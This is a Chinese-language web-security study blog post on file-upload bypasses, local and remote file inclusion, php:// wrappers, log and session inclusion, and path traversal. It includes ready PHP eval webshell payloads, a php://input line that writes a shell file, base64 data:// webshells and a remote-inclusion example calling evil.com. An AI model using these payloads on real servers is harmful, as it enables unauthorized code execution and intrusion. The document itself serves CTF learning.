---
title: "Weber 的自我修养 Ⅷ：文件上传与包含篇"
date: 2026-12-07T10:00:00+08:00
lastmod: 2026-12-07T10:00:00+08:00
draft: false
description: "文件上传与包含篇：前端/MIME/文件头/.htaccess/截断等上传绕过、OSS 与站库分离等真实场景、LFI/RFI 与 php:// 伪协议全家桶、包含日志与 Session、任意文件读取与参数遍历"
tags: ["Web安全", "文件上传", "文件包含"]
categories: ["技术笔记"]
---

# 前言

一个Web狗的自我修养

{{< alert "lightbulb" >}}
学了这么久了,也有一年了,浑浑噩噩的,抽课余时间学.还是很菜.又到了找班上的年纪.在此发现对于web的学习或者说对于整个安全方向的学习,我着相了,为什么这么说呢.我总是想着从基础一步一步堆上去,但殊不知基础这个东西太广泛我觉得应该是遇到一个去学一个,在学某个点的途中一定有你还不知道的其他点就tm跟goto一样再点进去看接着学.看多了就记住了.
{{< /alert >}}

# UPloads

文件上传漏洞一般伴随的就是写马拿shell，是getshell一个绕不开的利用点，文件上传漏洞呢其实主要是服务器对上传文件的解析差异而导致的。

## 常见的场景及绕过方式

### 前端校验

传图片，常规图片上传，以 upload-labs 的情况来说几个点就是前端过滤和后端校验。前端过滤就是说检验逻辑写在前端的js语句中，这种情况可以直接禁用js，或者抓包改包或者构造本地页提交可以注意是否有SOP策略如果有SOP策略一般不建议写本地表单提交，而且也不太方便，这里我比较推荐的是通过抓包改包来绕过前端校验。

### .htaccess绕过

针对使用apache来部署服务的服务器，可以使用传入.htaccess来改变服务器对后缀的实际解析，比如传入的后缀是图片经过攻击者上传的.htaccess文件修改了解析规则后可以实际被解析为php文件。利用条件还是比较苛刻，他需要服务器在apache下的`httpd.conf`文件更改。 启用`.htaccess`，需要修改httpd.conf，启用`AllowOverride`，并可以用AllowOverride限制特定命令的使用。文件内容可以这样写`setHandler application/x-httpd-php`或者`AddType application/x-httpd-php .php`当然还有很多写法不局限

### MIME绕过

![image-20261202113100652](image-20261202113100652.png)

如图这个地方的Content-Type就是MIME，如果服务器校验的是这个位置的字段的话那么只需要改这里就能随便让绕过，当然一般肯定不是这样的还会配合后缀名判断去搞。

### 文件头绕过

常见的文件头标志如下（十六进制对应）

| JPEG    | FFD8FF         |
| ------- | -------------- |
| PNG     | 89504E47       |
| GIF     | 4749463861     |
| HTML    | 68746D6C3E     |
| ZIP     | 504B0304       |
| RAR     | 52617221       |
| PDF     | 255044462D312E |
| XLS/DOC | D0CF11E0       |

常用的绕过则是这样的

```text
GIF89a
<?php @eval($_REQUEST['1']);?>
//当然还有其他的头比如
//GIF：GIF89a
//PNG：‰PNG （\x89PNG\r\n\x1a\n）
//JPG：ÿØÿà （\xff\xd8\xff\xe0）
//JPEG：ÿØÿÛ
//BMP：BM
//TIFF：II* / MM*
//ZIP：PK\x03\x04
//RAR：Rar!
//PDF：%PDF-
```

其实可以看到给出的十六进制转ascii过后就是下面的内容，不行大家可以拖进 010 或者其他二进制查看器再自己看看。

### 截断

截断的利用条件导致他很受限，比如最正常的对php版本有限制要求，那么在常规的思路中我们见的多的就是%00截断和`move_uploaded_file`存在时/.被忽略这些用于绕过后缀检测。加上现在遇到的大多数的比赛环境的php都是8.5往上了所以基本也不再怎么考虑截断了。

### 常规的绕过思路

常规的绕过思路其实也是其他漏洞那里一样的诸如双写绕过(这是因为有意把不安全字符替换成空)，编码绕过(具体要看服务怎么解析编码)，大小写绕过和扩展名绕过，其实实际上放在真实环境中有时候可以有时候不太可以。

### 真实场景

其实在生产环境中我们遇到比较多的情况其实是对方使用OSS存储，这个时候其实就要看能不能发现AKSK打云存储桶接管还有就是最开始在常识篇里提到的站库分离，其实就是文件的存储路径不在当前你能控制上传的这个站点也就是说当前站点只提供了上传功能而没有提供存储功能这个时候呢，就接着打能存储的站点就行了。还有比较常见的一点就是传上去了但是没有执行权限，这在AWD中经常用作一种保守的防御手段就是让存储路径没有执行权限这样就限制了webshell。这种情况看吧，看能不能控制上传路径能控制上传路径的话就可以把它上传到有执行权限的路径下。还有一种就是对方的源码使用的是文件解析协议也就是用data://协议去解析和加载文件，这种情况传一般的 webshell 肯定是不行的，其实这种情况更多我认为可以考虑文件包含，因为这个思路是在某次题目里面学到的，实战中暂时没有遇到可以绕过的情况。简单来说就是data://协议的内容我们完全可控的时候把内容进行修改去绕过包含出其他文件比如解析到/etc/passwd这种但是这个emmm，实战中我暂时没有用到过这招，成功几率很低而且现在 Upload 漏洞其实也相对较少。还有就是逻辑漏洞，这个就一般需要源码了，逻辑漏洞是说不完的我也不献丑了。

# 文件包含

简单概述一下文件包含分两种：本地和远程即LFI和RFI以php为例

```php
<?php
 include $_POST['file'];

//同级存在1.php
//能实现包含的还有include_once，require和require_once这三个但是有不同，带_once的都是不会二次执行已包含的文件的而require在面对所给的文件不存在时会直接终止所以其实现在用的多的也是require实际中，而include类别的只会报错而已。
```

这样做了之后比如我的同级目录有一个1.php内容是执行phpinfo();那么我们传参一个POST的file=1.php就可以执行phpinfo();然后由此就延伸出来各种我们说的file:///etc/passwd。等常见的协议包含。远程包含呢就是我自己在VPS上搭建一个然后留一个webshell或者啥的是吧然后直接传file=http://evil.com/shell.php就执行了。但是远程包含我们一般不考虑，这个需要到 php.ini 里打开 `allow_url_include` 才可以（`allow_url_fopen` 也得是 On，上面表格里 data:// 和 http:// 那两行就是这俩开关的关系）。

### php伪协议

我们之前说xss的时候提到过js伪协议`javascript://`是吧这里也有php伪协议也就是`php://`借一下某大佬的表格

| 协议名称                           | 功能                                                         | `allow_url_fopen` | `allow_url_include` | 示例                                                         |
| ---------------------------------- | ------------------------------------------------------------ | ----------------- | ------------------- | ------------------------------------------------------------ |
| `file://`                          | 访问本地文件系统                                             | Off/On            | **无**              | `file:///flag`                                               |
| `data://`                          | 数据（RFC 2397）                                             | **On**            | **On**              | `data://text/plain,<?php phpinfo();?>` `data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+` |
| `http://`                          | 访问 HTTP(s) 网址                                            | **On**            | **On**              | `https://raw.githubusercontent.com/ProbiusOfficial/PHPinclude-labs/main/RFI` |
| `php://`                           | 访问各个输入/输出流（I/O streams）                           | Off/On            | 基于参数            | `php://xxx`                                                  |
| `php://input`                      | 访问请求的原始数据的只读流（RAW模式下POST中的DATA数据块）    | Off/On            | **On**              | `php://input` + [POST DATA部分]                              |
| `php://filter`                     | 用于数据流打开时的筛选过滤应用                               | Off/On            | Off/On              | `php://filter/x=A|B|C|/resouce=xxx`                          |
| `zlib:// compress.bzip2:// zip://` | 压缩流，可以访问压缩文件中的子文件，更重要的是不需要指定后缀名，支持任意后缀。 | Off/On            | Off/On              | `zip://[压缩文件绝对路径]#[压缩文件内的子文件名]` `compress.zlib://file.gz` `compress.bzip2://file.bz2` |
| `phar://`                          | PHP 归档，不受 `allow_url_*` 两个开关限制                    | 无要求            | 无要求              | `phar://test.zip/shell.txt`（`zip://test.zip%23shell.txt` 同理） |

phar:// 单独值得记一笔的是它读入包内文件时会**反序列化 metadata**，也就是 phar 反序列化——不需要真的走文件包含，只要 file_exists/is_file 这类文件系统函数碰一下 `phar://` 就能触发，配合 `POP 链`是 CTF 和实战里都常见的一个入口。

常用的绕过方法

```tex
php://input + [<?php fputs(fopen('shell.php','w'),'<?php @eval($_GET[cmd]); ?>'); ?>]
php://filter/convert.base64-encode/resource=flag.php
php://filter/string.rot13/resource=/flag
data://text/plain;base64,PD9waHAgZXZhbCgkX1BPU1RbJ2hlbGxvY3RmJ10pOz8+
```

这之类的还有很多，这里给大家推荐一下这个新版的hackbar

![image-20261206202303421](image-20261206202303421.png)

绿色这个更新了很多的payload或者问AI吧但是前提是自己要想得到或者给ai配置知识库，payloadsallthethings里也有。

### 包含日志

这个情况就是我们知道在php中文件包含会把所包含的文件当php代码执行

![image-20261206201024515](image-20261206201024515.png)

其实实际上日志里面会存在UA信息然后UA信息我们在抓包的时候改一个`<?php phpinfo();?>`是不是再包含日志就可以实现了呢

**常见日志默认路径：**

- Linux Apache：`/var/log/apache2/access.log`、`/var/log/httpd/access_log`
- Linux Nginx：`/var/log/nginx/access.log`
- Windows phpStudy：`C://phpStudy//Apache//logs//access.log`

### 包含Session

**Session 默认存储路径：**

- Linux：`/tmp/`、`/var/lib/php/session/`
- Windows：`C://Windows//Temp`

其实原理还是那两点首先是能找到包含的路径，然后就是所包含文件内容可以被修改，这只是提供了另一种思路而已在我看来。

# 任意文件读取/下载

在我看来其实与其说是任意文件读取/下载不如就是路径穿越那一类，好吧，其实我们比如说下载链接`http://download.com/www.zip/`比如这种直链下载就是访问这个URL自动触发下载，另一种是传参下载比如`http://download.com/www.zip/?file=download_file.apk`之类的通过传参来控制具体下载的文件，那么这个时候当参数暴露的时候我们就可以尝试路径遍历看看是否可以下载到敏感文件，包括采用传参的方式来进行增删改查等一系列操作也是一样的比如还有这种`http://download.com/www.zip/?file=download_file.apk&method=download`有些站点就会这样通过参数来控制具体操作，那你给他改成`http://download.com/www.zip/?file=download_file.apk&method=delete`是吧就删掉了呗当然具体情况还要看这里有没有权限限制，具体情况具体分析了嘛。这里只是举个例子而已